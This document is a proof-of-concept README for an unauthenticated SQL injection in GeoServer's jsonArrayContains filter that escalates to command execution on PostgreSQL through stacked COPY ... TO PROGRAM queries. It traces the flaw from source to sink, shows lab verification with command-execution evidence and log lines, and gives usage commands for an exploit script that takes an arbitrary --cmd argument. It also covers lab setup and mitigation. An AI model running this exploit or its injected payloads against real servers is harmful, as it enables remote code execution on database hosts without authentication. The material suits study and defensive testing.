# GeoServer `jsonArrayContains` SQLi → PostgreSQL RCE (0day, no CVE)

- **Disclosed**: 2026-08-12 by @q1uf3ng; in-the-wild exploitation observed by watchTowr/ThreatHunters
- **Affects**: GeoServer 3.0.0 (GeoTools 35.0, `jsonb_path_exists` regression introduced by GEOT-7589)
  + PostgreSQL 12+ (PostGIS datastore); older branches (30.x/31.x) received backported fixes;
  **no official CVE number yet**
- **Type**: Unauthenticated SQL injection → stacked queries → `COPY ... TO PROGRAM` → RCE
- **Prerequisites**:
  1. a layer backed by a PostgreSQL/PostGIS datastore with JSON/JSONB columns
  2. the datastore role holds `pg_execute_server_program` or is a superuser (otherwise SQLi alone cannot reach RCE)
  3. WFS 2.0 is anonymously reachable

## Root Cause (source→sink)

WFS `CQL_FILTER` → `CQLFilterKvpParser` → ECQL → `PostgisFilterToSQL` recognizes `jsonArrayContains` →
`FilterToSqlHelper.constructEquality` (the PG12+ `jsonb_path_exists` branch introduced by GEOT-7589)
concatenates the third argument **unescaped** into the SQL. pgJDBC 42.7.11 defaults to
`preferQueryMode=extended`, which still splits semicolon statements into CompositeQuery executed in order.
When the datastore role has server-program permission, stacking `COPY (SELECT 1) TO PROGRAM 'cmd'`
executes the command as the database service OS user.

## Verification Results (2026-08-14 local reproduction)

Environment: official GeoServer 3.0.0 image + postgis/postgis:16-3.5-alpine (pinned digest),
datastore using the `postgres` superuser (isolated environment only).

| Check | Result |
|---|---|
| baseline (valid jsonArrayContains) | ✅ HTTP 200 |
| non-JSON column trigger | ✅ HTTP 400 |
| stacked `SELECT 1` | ✅ HTTP 400 |
| `COPY ... TO PROGRAM 'id > /tmp/jac_rce_<token>.txt; date +%s >> ...'` | ✅ **command execution** |

Evidence (inside the DB container + PG log):

```text
# db container
-rw------- 1 postgres postgres 65 Aug 14 02:12 /tmp/jac_rce_5c01b1c3.txt
uid=70(postgres) gid=70(postgres) groups=70(postgres)
1786673572

# PostgreSQL log (log_statement=all)
LOG:  execute <unnamed>:  COPY (SELECT 1) TO PROGRAM 'id > /tmp/jac_rce_5c01b1c3.txt; date +%s >> /tmp/jac_rce_5c01b1c3.txt' --")')) LIMIT 1000000) gt_limited_
```

> Note: HTTP 400 is only the stacking signal and is **not** proof of RCE; rely on the marker file + PG log.

## Usage

```bash
# Probe (no injection request)
python3 exp.py check http://127.0.0.1:3205/geoserver

# Execute a command (writes a marker; verify on the DB host)
python3 exp.py exploit http://127.0.0.1:3205/geoserver \
    --cmd "id > /tmp/jac_poc.txt; date +%s >> /tmp/jac_poc.txt" \
    --workspace jac_sqli --layer poi_info --column mp

# Verify
docker compose exec -T db sh -lc 'cat /tmp/jac_poc.txt'
docker compose logs --no-color db | grep 'COPY (SELECT 1) TO PROGRAM'
```

## Environment Setup

Reference research repo `/tmp/pocs/GeoServer-jsonArrayContains-PG-RCE`:

```bash
cd lab
# local adjustments: point compose to local postgis image tag, geoserver to :3.0.0 tag,
# port 8085 -> 3205 (update configure_geoserver.sh / probe.py accordingly)
export PG_PASSWORD=$(openssl rand -hex 24) GS_ADMIN_PASSWORD=$(openssl rand -hex 24)
docker compose up -d
./configure_geoserver.sh
python3 probe.py --execute-marker --evidence-dir evidence-run
./capture_evidence.sh evidence-run
```

## Mitigation

- Upgrade to a GeoServer/GeoTools version containing the GEOT-7589 fix (30.x/31.x backports + 3.0.x fix)
- Do not use superuser / do not grant `pg_execute_server_program` to production datastores
- Restrict anonymous WFS access
